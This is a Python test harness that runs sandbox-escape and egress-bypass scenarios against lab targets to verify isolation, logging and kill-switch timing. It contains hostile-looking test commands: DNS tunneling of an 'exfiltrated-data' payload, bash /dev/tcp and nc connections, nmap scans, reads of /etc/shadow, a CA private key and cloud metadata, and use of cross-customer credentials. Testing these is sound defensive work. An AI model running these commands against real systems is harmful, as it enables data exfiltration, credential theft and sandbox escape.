#!/usr/bin/env python3
"""Spike runner: executes the scenarios in docs/threat-model/spike-scenarios.md.

Runs INSIDE the spike VM (lab/vm) as the user that owns the OpenShell gateway, with
passwordless sudo for reading rootful lab target logs and for nftables.

Evidence model
  - Target side: lab targets log every HTTP request, TCP connection/data, UDP datagram
    and DNS query (lab/vm/target.py). "Denied" means the client failed AND the target
    logged nothing for that attempt.
  - Enforcement side: OpenShell OCSF log lines (`openshell logs <sandbox>`).
  - Every attempt is written as an Event Schema event (schema/event.schema.json) with
    details.scenario_id, details.expected and details.observed.

Usage: python3 run.py [--out DIR] [--only S01,S02,...]
"""
import argparse
import json
import os
import re
import subprocess
import sys
import time
import uuid
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
POL = os.path.join(HERE, "policies")
IMAGE = "localhost/spike-tools:1"
A, B, K = "cust-a", "cust-b", "cust-k"          # sandbox names
SANDBOX_CUSTOMER = {A: "cust-a", B: "cust-b", K: "cust-a"}
SCOPE = {A: ("scope-a-v1", "v1"), B: ("scope-b-v1", "v1"), K: ("scope-a-v1", "v1")}
IN, SHARED, OUT, OUT6 = "198.51.100.20", "198.51.100.30", "203.0.113.50", "2001:db8:1::50"

EVENTS, RESULTS, ATTEMPTS = [], [], []


# ---------------------------------------------------------------- helpers
def sh(cmd, timeout=60, check=False):
    p = subprocess.run(cmd, shell=isinstance(cmd, str), capture_output=True, text=True, timeout=timeout)
    if check and p.returncode:
        raise RuntimeError(f"{cmd}: {p.stderr.strip()}")
    return p.returncode, (p.stdout + p.stderr).strip()


def sx(sb, script, timeout=40):
    """Run a shell script inside a sandbox; returns (rc, output)."""
    try:
        return sh(["openshell", "sandbox", "exec", "-n", sb, "--no-tty", "--", "sh", "-c", script],
                  timeout=timeout)
    except subprocess.TimeoutExpired:
        return 124, "timeout"


def bg(sb, script):
    return subprocess.Popen(["openshell", "sandbox", "exec", "-n", sb, "--no-tty", "--", "sh", "-c", script],
                            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)


def target_log(name, since, until=None):
    _, out = sh(["sudo", "podman", "logs", name], timeout=30)
    rows = []
    for line in out.splitlines():
        try:
            r = json.loads(line)
        except ValueError:
            continue
        if r.get("ts", 0) >= since and (until is None or r["ts"] <= until):
            rows.append(r)
    return rows


def hits(names, since, until=None, marker=None, kinds=None):
    rows = []
    for n in names:
        for r in target_log(n, since, until):
            if kinds and r["kind"] not in kinds:
                continue
            if marker and marker not in (r.get("path") or "") and marker not in (r.get("qname") or ""):
                continue
            rows.append(r)
    return rows


def ocsf(sb, since, until=None):
    _, out = sh(["openshell", "logs", sb, "-n", "5000"], timeout=60)
    rows = []
    for line in out.splitlines():
        m = re.match(r"\[(\d+\.\d+)\]", line)
        if m and float(m.group(1)) >= since and (until is None or float(m.group(1)) <= until):
            rows.append(line)
    return rows


def now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def event(sid, sb, event_type, target, action, observed, expected, reason, **details):
    policy_id, scope_version = SCOPE.get(sb, ("default-deny", "v0"))
    decision = {"allow": "Allow", "deny": "Deny"}.get(observed, "Deny")
    EVENTS.append({
        "event_id": str(uuid.uuid4()), "timestamp": now_iso(),
        "customer_id": SANDBOX_CUSTOMER.get(sb, "cust-lab"), "operation_id": "op-spike-1",
        "agent_id": sb, "event_type": event_type, "source": f"sandbox/{sb}", "target": target,
        "action": action, "decision": decision, "reason": reason, "policy_id": policy_id,
        "scope_version": scope_version,
        "details": {"scenario_id": sid, "expected": expected, "observed": observed, **details},
    })


def attempt(sid, sb, desc, script, target, expect, watch, marker=None, kinds=None,
            event_type="network.connect", ok_rc=None):
    """Run a network attempt and decide from target-side evidence whether it was delivered."""
    t0 = time.time()
    rc, out = sx(sb, script)
    time.sleep(0.4)
    t1 = time.time()
    got = hits(watch, t0, t1, marker, kinds)
    observed = "allow" if got else "deny"
    if ok_rc is not None and expect == "allow":          # positive controls also need a clean exit
        observed = "allow" if (got and rc in ok_rc) else "deny"
    ATTEMPTS.append({"sid": sid, "sb": sb, "target": target, "t0": t0, "t1": t1,
                     "observed": observed})
    event(sid, sb, event_type, target, desc, observed, expect,
          "delivered to target" if got else "no delivery observed at target",
          client_rc=rc, client_output=out[-300:], target_hits=len(got))
    return observed == expect, f"{desc}: expected {expect}, observed {observed} (rc={rc}, hits={len(got)})"


def check(sid, sb, desc, script, predicate, event_type, target, action, expect="deny"):
    """Non-network checks: pass when predicate(rc, output) is True."""
    rc, out = sx(sb, script)
    ok = bool(predicate(rc, out))
    observed = expect if ok else ("allow" if expect == "deny" else "deny")
    event(sid, sb, event_type, target, action, observed, expect, desc, client_rc=rc,
          client_output=out[-300:])
    return ok, f"{desc}: {'as expected' if ok else 'UNEXPECTED'} (rc={rc}) {out[-160:]!r}"


def record(sid, title, verdict, notes, criterion=None, metrics=None):
    RESULTS.append({"id": sid, "title": title, "verdict": verdict, "criterion": criterion,
                    "notes": notes, "metrics": metrics or {}})
    print(f"[{verdict:^8}] {sid} {title}", flush=True)
    for n in notes:
        print(f"           - {n}", flush=True)


def run_checks(sid, title, items, criterion=None):
    oks, notes = [], []
    for it in items:
        ok, note = it()
        oks.append(ok)
        notes.append(("OK   " if ok else "FAIL ") + note)
    record(sid, title, "PASS" if all(oks) else "FAIL", notes, criterion)


def create_sandbox(name, policy, providers=(), extra=()):
    sh(["openshell", "sandbox", "delete", name], timeout=60)
    for _ in range(60):
        if name not in sh(["openshell", "sandbox", "list"])[1]:
            break
        time.sleep(1)
    cmd = ["openshell", "sandbox", "create", "--name", name, "--from", IMAGE,
           "--policy", os.path.join(POL, policy), "--detach", "--no-tty", *extra]
    for p in providers:
        cmd += ["--provider", p]
    sh(cmd, timeout=180, check=True)
    for _ in range(60):
        if sx(name, "true", timeout=15)[0] == 0:
            # warm up DNS mappings / first-use binary pins with harmless calls
            return
        time.sleep(1)
    raise RuntimeError(f"sandbox {name} not ready")


def curl(url, extra=""):
    return f"curl -s -m5 -o /dev/null -w '%{{http_code}}' {extra} '{url}'"


STREAMER = r"""
import socket, sys, time
host, port, secs = sys.argv[1], int(sys.argv[2]), float(sys.argv[3])
s = socket.create_connection((host, port), timeout=5)
end = time.time() + secs
while time.time() < end:
    s.sendall(b"x" * 100)
    time.sleep(0.02)
"""


def stream(sb, host, port, secs):
    script = f"python3 -c '{STREAMER}' {host} {port} {secs}"
    return bg(sb, script)


def workload_of(sb):
    return [n for n in sh("podman ps --format '{{.Names}}'")[1].split() if f"--{sb}-" in n][0]


def supervisor_of(sb):
    """The supervisor container shares the sandbox UUID with its workload container."""
    return "openshell-supervisor-" + workload_of(sb).split(f"--{sb}-")[1]


def nft_block(sb):
    """Additional enforcement layer: drop all egress of the sandbox's supervisor (its proxy) by cgroup."""
    pid = sh(["podman", "inspect", supervisor_of(sb), "--format", "{{.State.Pid}}"])[1]
    cg = open(f"/proc/{pid}/cgroup").read().strip().split("::/")[1]
    with open("/tmp/redline_ks.nft", "w") as f:
        f.write("table inet redline_ks {\n chain out {\n  type filter hook output priority -10; policy accept;\n"
                f"  socket cgroupv2 level {cg.count('/') + 1} \"{cg}\" counter drop\n }}\n}}\n")
    return sh("sudo nft -f /tmp/redline_ks.nft", timeout=10)


def nft_unblock():
    sh("sudo nft delete table inet redline_ks", timeout=10)


def last_data(target, since):
    rows = [r for r in target_log(target, since) if r["kind"] == "tcp_data"]
    return max((r["ts"] for r in rows), default=None), len(rows)


# ---------------------------------------------------------------- scenarios
def s01():
    run_checks("S01", "HTTP to out-of-scope IP", [
        lambda: attempt("S01", A, "http 203.0.113.50:8080", curl(f"http://{OUT}:8080/S01"),
                        f"{OUT}:8080", "deny", ["target-out"], "/S01"),
        lambda: attempt("S01", A, "http out.lab.test:8080", curl("http://out.lab.test:8080/S01b"),
                        "out.lab.test:8080", "deny", ["target-out"], "/S01b"),
    ], "Out-of-scope HTTP/HTTPS")


def s02():
    run_checks("S02", "HTTPS to out-of-scope domain and IP", [
        lambda: attempt("S02", A, "https out.lab.test:8443", curl("https://out.lab.test:8443/S02"),
                        "out.lab.test:8443", "deny", ["target-out"], "/S02"),
        lambda: attempt("S02", A, "https 203.0.113.50:8443 (insecure)",
                        curl(f"https://{OUT}:8443/S02b", "-k"), f"{OUT}:8443", "deny",
                        ["target-out"], "/S02b"),
    ], "Out-of-scope HTTP/HTTPS")


def s03():
    # Customers A and B have providers bound to <name>:8080/api/**, which narrows that endpoint
    # to the provider's L7 rules (see S03 note); name-based positive controls therefore use /api/.
    run_checks("S03", "Positive control: in-scope HTTP/HTTPS", [
        lambda: attempt("S03", A, "http in.lab.test:8080/api", curl("http://in.lab.test:8080/api/S03"),
                        "in.lab.test:8080", "allow", ["target-in"], "/api/S03", ok_rc=[0]),
        lambda: check("S03", A, "provider binding narrows the scope endpoint: non-/api path on in.lab.test:8080",
                      curl("http://in.lab.test:8080/S03-narrow"), lambda rc, o: o.strip() == "403",
                      "network.connect", "in.lab.test:8080", "GET /S03-narrow"),
        lambda: attempt("S03", A, "http 198.51.100.20:8080", curl(f"http://{IN}:8080/S03b"),
                        f"{IN}:8080", "allow", ["target-in"], "/S03b", ok_rc=[0]),
        lambda: attempt("S03", A, "https in.lab.test:8443", curl("https://in.lab.test:8443/S03c"),
                        "in.lab.test:8443", "allow", ["target-in"], "/S03c", ok_rc=[0]),
        lambda: attempt("S03", B, "customer B: http shared.lab.test:8080",
                        curl("http://shared.lab.test:8080/api/S03d"), "shared.lab.test:8080", "allow",
                        ["target-shared"], "/api/S03d", ok_rc=[0]),
    ])


def redirect_attempt(desc, script, target, marker):
    """Deny only counts if the in-scope target actually served the redirect."""
    t0 = time.time()
    ok, note = attempt("S04", A, desc, script, target, "deny", ["target-out"], marker)
    served = [r for r in target_log("target-in", t0) if (r.get("path") or "").startswith("/redirect")
              and marker in r.get("path", "")]
    return ok and bool(served), f"{note}; redirect served by in-scope target: {bool(served)}"


def s04():
    run_checks("S04", "Redirect from in-scope to out-of-scope", [
        lambda: redirect_attempt("curl -L follows 302 to out-of-scope IP",
                                 curl(f"http://{IN}:8080/redirect?to=http://{OUT}:8080/S04", "-L"),
                                 f"{OUT}:8080", "/S04"),
        lambda: redirect_attempt("python urllib follows 302 to out-of-scope name",
                                 "python3 -c \"import urllib.request as u; u.urlopen('http://"
                                 f"{IN}:8080/redirect?to=http://out.lab.test:8080/S04b', timeout=5)\"",
                                 "out.lab.test:8080", "/S04b"),
    ], "Bypass (DNS, IPv6, redirect)")


def s05():
    items = [lambda: attempt("S05", A, "allowed name mixed.lab.test resolving out of scope",
                             curl("http://mixed.lab.test:8080/S05"), "mixed.lab.test:8080", "deny",
                             ["target-out"], "/S05")]
    for i in range(6):
        items.append(lambda i=i: attempt(
            "S05", A, f"rebind.lab.test attempt {i + 1} (alternating DNS answer)",
            curl(f"http://rebind.lab.test:8080/S05r{i}"), "rebind.lab.test:8080", "deny",
            ["target-out"], f"/S05r{i}"))
    run_checks("S05", "DNS manipulation and rebinding", items, "Bypass (DNS, IPv6, redirect)")


def s06():
    run_checks("S06", "Shared IP / connect-to / Host header", [
        lambda: attempt("S06", A, "in-scope name, connection forced to out-of-scope IP",
                        curl("http://in.lab.test:8080/S06", f"--connect-to in.lab.test:8080:{OUT}:8080"),
                        f"{OUT}:8080", "deny", ["target-out"], "/S06"),
        lambda: attempt("S06", A, "Host header of out-of-scope name sent to in-scope IP (reaches in-scope only)",
                        curl(f"http://{IN}:8080/S06b", "-H 'Host: out.lab.test'"), f"{IN}:8080",
                        "deny", ["target-out", "target-shared"], "/S06b"),
        lambda: attempt("S06", A, "neighbour host in same subnet (198.51.100.30, not in scope)",
                        curl(f"http://{SHARED}:8080/S06c"), f"{SHARED}:8080", "deny",
                        ["target-shared"], "/S06c"),
    ], "Bypass (DNS, IPv6, redirect)")


def s07():
    run_checks("S07", "IPv6 to out-of-scope", [
        lambda: attempt("S07", A, "http [2001:db8:1::50]:8080", curl(f"http://[{OUT6}]:8080/S07"),
                        f"[{OUT6}]:8080", "deny", ["target-out6"], "/S07"),
        lambda: attempt("S07", A, "http out6.lab.test:8080 (AAAA only)", curl("http://out6.lab.test:8080/S07b"),
                        "out6.lab.test:8080", "deny", ["target-out6"], "/S07b"),
        lambda: attempt("S07", A, "python AF_INET6 connect", "python3 -c \"import socket; "
                        f"s=socket.create_connection(('{OUT6}',9000),timeout=4); s.send(b'S07')\"",
                        f"[{OUT6}]:9000", "deny", ["target-out6"], kinds=["tcp_connect"]),
    ], "Bypass (DNS, IPv6, redirect)")


def s08():
    dec = str((203 << 24) + (0 << 16) + (113 << 8) + 50)
    forms = [("decimal", f"http://{dec}:8080/S08a", "/S08a"),
             ("octal", "http://0313.0.0161.062:8080/S08b", "/S08b"),
             ("hex", "http://0xcb007132:8080/S08c", "/S08c"),
             ("ipv4-mapped ipv6", f"http://[::ffff:{OUT}]:8080/S08d", "/S08d")]
    run_checks("S08", "Alternative IP notations", [
        (lambda f=f: attempt("S08", A, f"{f[0]} notation", curl(f[1]), f[1], "deny", ["target-out"], f[2]))
        for f in forms], "Bypass (DNS, IPv6, redirect)")


def s09():
    run_checks("S09", "Raw TCP out of scope and on non-allowed port", [
        lambda: attempt("S09", A, "nc 203.0.113.50:9000", f"echo S09 | nc -w2 {OUT} 9000", f"{OUT}:9000",
                        "deny", ["target-out"], kinds=["tcp_connect"]),
        lambda: attempt("S09", A, "python raw TCP 203.0.113.50:9000", "python3 -c \"import socket; "
                        f"socket.create_connection(('{OUT}',9000),timeout=4).send(b'x')\"", f"{OUT}:9000",
                        "deny", ["target-out"], kinds=["tcp_connect"]),
        lambda: attempt("S09", A, "nc 198.51.100.30:9000 (other customer's target)",
                        f"echo S09 | nc -w2 {SHARED} 9000", f"{SHARED}:9000", "deny", ["target-shared"],
                        kinds=["tcp_connect"]),
        lambda: attempt("S09", A, "positive control: raw TCP 198.51.100.20:9000",
                        f"echo S09 | nc -w2 {IN} 9000", f"{IN}:9000", "allow", ["target-in"],
                        kinds=["tcp_connect"]),
    ], "Out-of-scope raw TCP/UDP")


def s10():
    run_checks("S10", "UDP egress", [
        lambda: attempt("S10", A, "udp 203.0.113.50:9001", f"echo S10 | nc -u -w2 {OUT} 9001",
                        f"{OUT}:9001/udp", "deny", ["target-out"], kinds=["udp"], event_type="network.connect"),
        lambda: attempt("S10", A, "udp in-scope 198.51.100.20:9001 (UDP not in policy)",
                        f"echo S10 | nc -u -w2 {IN} 9001", f"{IN}:9001/udp", "deny", ["target-in"],
                        kinds=["udp"]),
        lambda: attempt("S10", A, "direct DNS query to lab resolver 198.51.100.53",
                        "dig +time=2 +tries=1 @198.51.100.53 s10-direct.lab.test", "198.51.100.53:53/udp",
                        "deny", ["lab-dns"], "s10-direct", event_type="network.dns"),
        lambda: attempt("S10", A, "python UDP sendto 203.0.113.50:9001", "python3 -c \"import socket; "
                        f"socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(b'x', ('{OUT}',9001))\"",
                        f"{OUT}:9001/udp", "deny", ["target-out"], kinds=["udp"]),
    ], "Out-of-scope raw TCP/UDP")


def s11():
    run_checks("S11", "ICMP", [
        lambda: check("S11", A, "ping out-of-scope", f"ping -c1 -W2 {OUT}",
                      lambda rc, o: rc != 0, "network.connect", f"{OUT}/icmp", "icmp echo"),
        lambda: check("S11", A, "python raw ICMP socket", "python3 -c \"import socket; "
                      "socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)\"",
                      lambda rc, o: rc != 0, "network.connect", f"{OUT}/icmp", "raw icmp socket"),
        lambda: check("S11", A, "python unprivileged ICMP datagram socket", "python3 -c \"import socket; "
                      "socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_ICMP)\"",
                      lambda rc, o: rc != 0, "network.connect", f"{OUT}/icmp", "icmp dgram socket"),
    ], "Out-of-scope raw TCP/UDP")


def s12():
    run_checks("S12", "DoH and DoT to out-of-scope resolver", [
        lambda: attempt("S12", A, "DoH https://203.0.113.50:8443/dns-query",
                        curl(f"https://{OUT}:8443/dns-query?S12", "-k"), f"{OUT}:8443", "deny",
                        ["target-out"], "dns-query"),
        lambda: attempt("S12", A, "DoT tcp 203.0.113.50:853", f"echo x | nc -w2 {OUT} 853", f"{OUT}:853",
                        "deny", ["target-out"], kinds=["tcp_connect"]),
    ], "Bypass (DNS, IPv6, redirect)")


def s13():
    payload = "6578666c7472617465642d64617461"     # hex("exfiltrated-data")
    run_checks("S13", "DNS tunneling", [
        lambda: attempt("S13", A, "dig data.tunnel.lab.test via sandbox resolver",
                        f"dig +time=2 +tries=1 {payload}.tunnel.lab.test", "tunnel.lab.test", "deny",
                        ["lab-dns"], "tunnel", event_type="network.dns"),
        lambda: attempt("S13", A, "getent hosts data.tunnel.lab.test",
                        f"getent hosts {payload}.t2.tunnel.lab.test", "tunnel.lab.test", "deny",
                        ["lab-dns"], "tunnel", event_type="network.dns"),
        lambda: attempt("S13", A, "subdomain of an allowed name (data.in.lab.test)",
                        f"getent hosts {payload}.in.lab.test", "in.lab.test", "deny", ["lab-dns"],
                        payload, event_type="network.dns"),
    ], "Bypass (DNS, IPv6, redirect)")


def s14():
    run_checks("S14", "Tools ignoring proxy settings", [
        lambda: attempt("S14", A, "curl --noproxy '*' with proxy vars unset",
                        "env -u HTTP_PROXY -u HTTPS_PROXY -u http_proxy " + curl(f"http://{OUT}:8080/S14", "--noproxy '*'"),
                        f"{OUT}:8080", "deny", ["target-out"], "/S14"),
        lambda: attempt("S14", A, "nmap -sT connect scan", f"nmap -sT -Pn -n -p 8080,9000 {OUT}",
                        f"{OUT}:8080,9000", "deny", ["target-out"], kinds=["tcp_connect", "http"]),
        lambda: attempt("S14", A, "bash /dev/tcp to IN-scope target (bash not an allowed binary)",
                        f"bash -c 'exec 3<>/dev/tcp/{IN}/9000; echo S14 >&3'", f"{IN}:9000", "deny",
                        ["target-in"], kinds=["tcp_connect"]),
        lambda: attempt("S14", A, "copied curl binary (/tmp/curl) to IN-scope target",
                        "cp /usr/bin/curl /tmp/curl && /tmp/curl -s -m5 -o /dev/null "
                        f"http://{IN}:8080/S14d", f"{IN}:8080", "deny", ["target-in"], "/S14d"),
    ], "Bypass (DNS, IPv6, redirect)")


def s15():
    run_checks("S15", "Raw socket SYN scan", [
        lambda: check("S15", A, "nmap -sS refused", f"nmap -sS -Pn -n -p 8080 {OUT}",
                      lambda rc, o: not hits(["target-out"], time.time() - 15, kinds=["tcp_connect", "http"])
                      and ("root" in o.lower() or "permitted" in o.lower() or "failed" in o.lower()
                           or "filtered" in o.lower() or rc != 0),
                      "network.connect", f"{OUT}:8080", "syn scan"),
        lambda: check("S15", A, "AF_PACKET socket refused", "python3 -c \"import socket; "
                      "socket.socket(socket.AF_PACKET, socket.SOCK_RAW)\"", lambda rc, o: rc != 0,
                      "network.connect", "link-layer", "packet socket"),
    ], "Bypass (DNS, IPv6, redirect)")


def s16():
    run_checks("S16", "Cross-customer network access", [
        lambda: attempt("S16", A, "A -> B's target shared.lab.test:8080", curl("http://shared.lab.test:8080/S16"),
                        "shared.lab.test:8080", "deny", ["target-shared"], "/S16"),
        lambda: attempt("S16", A, "A -> B's target 198.51.100.30:9000", f"echo S16 | nc -w2 {SHARED} 9000",
                        f"{SHARED}:9000", "deny", ["target-shared"], kinds=["tcp_connect"]),
        lambda: attempt("S16", B, "B -> A's target in.lab.test:8080", curl("http://in.lab.test:8080/S16b"),
                        "in.lab.test:8080", "deny", ["target-in"], "/S16b"),
        lambda: check("S16", A, "A -> VM host (supervisors, gateway) via host.containers.internal",
                      "curl -s -m4 -o /dev/null -w '%{http_code}' http://host.containers.internal:17670; "
                      "nc -w2 -z 10.0.2.15 22", lambda rc, o: "000" in o and rc != 0, "network.connect",
                      "10.0.2.15", "connect to sandbox host"),
    ], "Cross-customer isolation")


def s17():
    sx(B, "echo B-PRIVATE-DATA > /sandbox/b-secret.txt; echo B-TMP > /tmp/b-tmp.txt")
    run_checks("S17", "Cross-customer file access", [
        lambda: check("S17", A, "search A's filesystem for B's files",
                      "grep -rIl --exclude-dir=proc --exclude-dir=sys B-PRIVATE-DATA / 2>/dev/null; "
                      "ls /sandbox /tmp", lambda rc, o: "b-secret" not in o and "b-tmp" not in o,
                      "file.access", "/sandbox/b-secret.txt", "read other customer's workspace"),
        lambda: check("S17", A, "container storage of other sandboxes not visible",
                      "ls /home /var/lib/containers /.openshell 2>&1",
                      lambda rc, o: "volumes" not in o and "b-secret" not in o, "file.access",
                      "/var/lib/containers", "list container storage"),
    ], "Cross-customer isolation")


def s18():
    run_checks("S18", "Cross-customer credential use", [
        lambda: check("S18", A, "A has no B placeholder in its environment", "env",
                      lambda rc, o: "LAB_API_TOKEN_B" not in o, "file.access", "env", "read env"),
        lambda: attempt("S18", A, "A sends its own placeholder to B's API",
                        curl("http://shared.lab.test:8080/api/S18", "-H \"Authorization: Bearer $LAB_API_TOKEN_A\""),
                        "shared.lab.test:8080", "deny", ["target-shared"], "/api/S18"),
        lambda: check("S18", A, "A's placeholder is not resolved for a non-bound endpoint (IP literal)",
                      curl(f"http://{IN}:8080/api/S18b", "-H \"Authorization: Bearer $LAB_API_TOKEN_A\""),
                      lambda rc, o: "200" not in o and not [
                          r for r in hits(["target-in"], time.time() - 10, marker="/api/S18b")
                          if "REAL-SECRET" in (r.get("authorization") or "")],
                      "network.connect", f"{IN}:8080", "credential at unbound endpoint"),
    ], "Cross-customer isolation")


def s19():
    run_checks("S19", "Filesystem access outside policy", [
        lambda: check("S19", A, "read /etc/shadow", "cat /etc/shadow", lambda rc, o: rc != 0,
                      "file.access", "/etc/shadow", "read"),
        lambda: check("S19", A, "write /usr/bin", "touch /usr/bin/pwned", lambda rc, o: rc != 0,
                      "file.access", "/usr/bin/pwned", "write"),
        lambda: check("S19", A, "write /etc/hosts", "echo 1.2.3.4 x >> /etc/hosts", lambda rc, o: rc != 0,
                      "file.access", "/etc/hosts", "write"),
        lambda: check("S19", A, "write /var/tmp (not in read_write)", "touch /var/tmp/x", lambda rc, o: rc != 0,
                      "file.access", "/var/tmp/x", "write"),
        lambda: check("S19", A, "write /root and /var (outside read_write)", "touch /root/x || touch /var/x",
                      lambda rc, o: rc != 0, "file.access", "/var/x", "write"),
        lambda: check("S19", A, "read OpenShell control channel", "ls /.openshell/channel",
                      lambda rc, o: rc != 0, "file.access", "/.openshell/channel", "read"),
        lambda: check("S19", A, "read supervisor CA private key",
                      "ls /run/openshell-supervisor-ca/material/; cat /run/openshell-supervisor-ca/material/*.key",
                      lambda rc, o: "PRIVATE KEY" not in o, "file.access",
                      "/run/openshell-supervisor-ca/material", "read"),
        lambda: check("S19", A, "positive control: write /tmp and /sandbox",
                      "touch /tmp/ok /sandbox/ok && echo written", lambda rc, o: rc == 0 and "written" in o,
                      "file.access", "/tmp/ok", "write", expect="allow"),
    ], "File access")


def s20():
    run_checks("S20", "Agent changes its own policy", [
        lambda: check("S20", A, "openshell CLI not present / unusable",
                      "openshell policy set cust-a --policy /tmp/x.yaml 2>&1 || true",
                      lambda rc, o: "not found" in o or "error" in o.lower(), "policy.change",
                      "gateway", "policy set"),
        lambda: check("S20", A, "gateway API on VM host loopback/IP",
                      "curl -sk -m4 -o /dev/null -w '%{http_code}' https://127.0.0.1:17670; echo; "
                      "curl -sk -m4 -o /dev/null -w '%{http_code}' https://10.0.2.15:17670",
                      lambda rc, o: "000\n000" in o or o.strip().replace("\n", "") == "000000",
                      "policy.change", "gateway:17670", "call gateway API"),
        lambda: check("S20", A, "supervisor control socket", "ls -la /.openshell/channel/control 2>&1; "
                      "ls /run/openshell 2>&1", lambda rc, o: "denied" in o.lower() or "no such" in o.lower(),
                      "policy.change", "/.openshell/channel/control", "open control channel"),
    ], "Policy protection (guideline principle)")


def s21():
    run_checks("S21", "Loopback and host services", [
        lambda: check("S21", A, "127.0.0.1:17670 (gateway)", curl("https://127.0.0.1:17670", "-k"),
                      lambda rc, o: o.strip().endswith("000"), "network.connect", "127.0.0.1:17670", "connect"),
        lambda: check("S21", A, "10.0.2.15:22 (VM host sshd)", "nc -w2 -z 10.0.2.15 22",
                      lambda rc, o: rc != 0, "network.connect", "10.0.2.15:22", "connect"),
        lambda: check("S21", A, "synthetic DNS range gateway 198.18.0.1", "nc -w2 -z 198.18.0.1 22",
                      lambda rc, o: rc != 0, "network.connect", "198.18.0.1:22", "connect"),
    ], "Bypass (DNS, IPv6, redirect)")


def s22():
    run_checks("S22", "Link-local / metadata", [
        lambda: check("S22", A, "169.254.169.254", curl("http://169.254.169.254/latest/meta-data/"),
                      lambda rc, o: o.strip().endswith("000"), "network.connect", "169.254.169.254:80", "connect"),
    ], "Bypass (DNS, IPv6, redirect)")


def s33():
    """Every attempt from S01-S22 must have an OCSF decision line in its time window."""
    notes, oks = [], []
    logs = {sb: ocsf(sb, min(a["t0"] for a in ATTEMPTS) - 1) for sb in {a["sb"] for a in ATTEMPTS}}
    for a in ATTEMPTS:
        win = [l for l in logs[a["sb"]]
               if a["t0"] - 0.5 <= float(re.match(r"\[(\d+\.\d+)\]", l).group(1)) <= a["t1"] + 0.5
               and ("DENIED" in l or "ALLOWED" in l or "REFUSE" in l)]
        ok = bool(win)
        oks.append(ok)
        if not ok:
            notes.append(f"FAIL no OCSF decision for {a['sid']} {a['target']} ({a['observed']})")
    notes.insert(0, f"{sum(oks)}/{len(oks)} attempts have an OCSF decision log line")
    record("S33", "Enforcement decisions are logged", "PASS" if all(oks) else "FAIL", notes,
           "Audit completeness (Event Schema evidence)")


# --- kill switch, revocation, fail-closed -----------------------------------
def s23():
    notes, metrics = [], {}
    create_sandbox(K, "customer-a.yaml")
    sx(K, curl(f"http://{IN}:8080/warm"))
    # (a) OpenShell-native: replace policy with deny-all
    p = stream(K, IN, 9000, 30)
    time.sleep(3)
    t0 = time.time()
    rc, out = sh(["openshell", "policy", "set", K, "--policy", os.path.join(POL, "kill.yaml"), "--yes", "--wait"])
    t_ack = time.time()
    time.sleep(6)
    last, n = last_data("target-in", t0 - 3)
    new_rc, _ = sx(K, f"echo x | nc -w2 {IN} 9000")
    native_ms = None if last is None else round((last - t0) * 1000)
    still_flowing = last is not None and last > t_ack + 1
    metrics["openshell_policy_ack_ms"] = round((t_ack - t0) * 1000)
    metrics["openshell_established_stream_last_data_after_trigger_ms"] = native_ms
    notes.append(f"OpenShell deny-all policy: ack {metrics['openshell_policy_ack_ms']} ms; established stream "
                 f"{'KEPT FLOWING' if still_flowing else 'stopped'} (last data {native_ms} ms after trigger); "
                 f"new connection {'blocked' if new_rc else 'ALLOWED'}")
    p.kill()
    event("S23", K, "killswitch.network", f"{IN}:9000", "openshell policy set deny-all",
          "deny" if not still_flowing else "allow", "deny", "kill via policy hot reload",
          latency_ms=native_ms, ack_ms=metrics["openshell_policy_ack_ms"])
    # (b) additional layer: nftables drop on the supervisor's cgroup
    sh(["openshell", "policy", "set", K, "--policy", os.path.join(POL, "customer-a.yaml"), "--yes", "--wait"])
    time.sleep(2)
    p = stream(K, IN, 9000, 30)
    time.sleep(3)
    t0 = time.time()
    rc_n, out_n = nft_block(K)
    t_ack = time.time()
    time.sleep(4)
    last, n = last_data("target-in", t0 - 3)
    nft_ms = None if last is None else round((last - t0) * 1000)
    metrics["nft_apply_ms"] = round((t_ack - t0) * 1000)
    metrics["nft_last_data_after_trigger_ms"] = nft_ms
    ok_nft = rc_n == 0 and nft_ms is not None and nft_ms <= 1000
    notes.append(f"nftables cgroup drop (rc={rc_n} {out_n[:80]}): applied in {metrics['nft_apply_ms']} ms; "
                 f"last data {nft_ms} ms after trigger")
    nft_unblock()
    p.kill()
    event("S23", K, "killswitch.network", f"{IN}:9000", "nftables cgroup drop",
          "deny" if ok_nft else "allow", "deny", "kill via nftables", latency_ms=nft_ms)
    native_ok = (not still_flowing) and native_ms is not None and native_ms <= 1000 and new_rc != 0
    verdict = "PASS" if native_ok else ("PASS+LAYER" if ok_nft else "FAIL")
    record("S23", "Kill switch: network cut <= 1 s", verdict, notes, "Network cut", metrics)


def s24():
    notes, metrics = [], {}
    create_sandbox(K, "customer-a.yaml")
    sx(K, "sleep 1000 >/dev/null 2>&1 & setsid sh -c 'while :; do :; done' >/dev/null 2>&1 & "
          "nohup python3 -c 'import time; time.sleep(1000)' >/dev/null 2>&1 & echo started")
    p = stream(K, IN, 9000, 60)
    time.sleep(3)
    names = [n for n in sh("podman ps --format '{{.Names}}'")[1].split() if K in n or "supervisor" in n]
    before = sh("podman ps -q | wc -l")[1]
    t0 = time.time()
    rc, out = sh(["openshell", "sandbox", "delete", K], timeout=60)
    t_cmd = time.time()
    gone = None
    for _ in range(200):
        _, ps = sh("podman ps --format '{{.Names}}'")
        if not any(f"--{K}-" in x for x in ps.split()):
            gone = time.time()
            break
        time.sleep(0.05)
    time.sleep(2)
    last, n = last_data("target-in", t0 - 3)
    metrics["delete_cmd_ms"] = round((t_cmd - t0) * 1000)
    metrics["workload_container_gone_ms"] = None if gone is None else round((gone - t0) * 1000)
    metrics["stream_last_data_after_trigger_ms"] = None if last is None else round((last - t0) * 1000)
    p.kill()
    ok = gone is not None and (gone - t0) <= 5 and (last is None or last - t0 <= 5)
    notes.append(f"`openshell sandbox delete`: command {metrics['delete_cmd_ms']} ms, workload container gone "
                 f"{metrics['workload_container_gone_ms']} ms, last stream data "
                 f"{metrics['stream_last_data_after_trigger_ms']} ms after trigger "
                 f"(children, setsid daemon and busy loop were running)")
    event("S24", K, "killswitch.process", f"sandbox/{K}", "sandbox delete", "deny" if ok else "allow", "deny",
          "process termination", latency_ms=metrics["workload_container_gone_ms"])
    # (b) additional layer: the Control Plane kills the sandbox containers directly (SIGKILL)
